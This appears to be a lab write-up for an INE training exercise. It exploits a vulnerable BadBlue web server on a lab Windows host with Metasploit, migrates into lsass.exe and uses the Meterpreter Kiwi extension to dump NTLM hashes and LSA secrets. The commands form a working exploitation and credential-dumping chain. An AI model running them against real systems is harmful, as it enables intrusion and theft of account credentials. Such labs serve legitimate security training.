# Windows: Meterpreter: Kiwi Extension

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali machine and a target Windows machine. The target machine running a vulnerable application will be accessible at **demo.ine.local**.

Your task is to fingerprint the application using the tools available on the Kali machine and then exploit the application using the appropriate Metasploit module. Then, use the meterpreter Kiwi plugin to extract sensitive data from the target's machine.

**Objective:** Exploit the application and find all the flags:

* Find Administrator and Student users NTLM hash.
* Dump LSA secrets to find Syskey

## Tools

The best tools for this lab are:

* Nmap
* Metasploit Framework

## Writeup

```sh
nmap -sSVC demo.ine.local
```

<figure><img src="../../../../../.gitbook/assets/image (88).png" alt=""><figcaption></figcaption></figure>

```sh
searchsploit BadBlue
```

<figure><img src="../../../../../.gitbook/assets/image (89).png" alt=""><figcaption></figcaption></figure>

```sh
msfconsole
exploit/windows/http/badblue_passthru
set rhosts demo.ine.local
run
```

<figure><img src="../../../../../.gitbook/assets/image (90).png" alt=""><figcaption></figcaption></figure>

<pre><code>migrate -N lsass.exe
<strong>load kiwi
</strong>creds_all
lsa_dump_sam
lsa_dump_secrets
</code></pre>

<figure><img src="../../../../../.gitbook/assets/image (91).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../../../.gitbook/assets/image (92).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../../../.gitbook/assets/image (93).png" alt=""><figcaption></figcaption></figure>
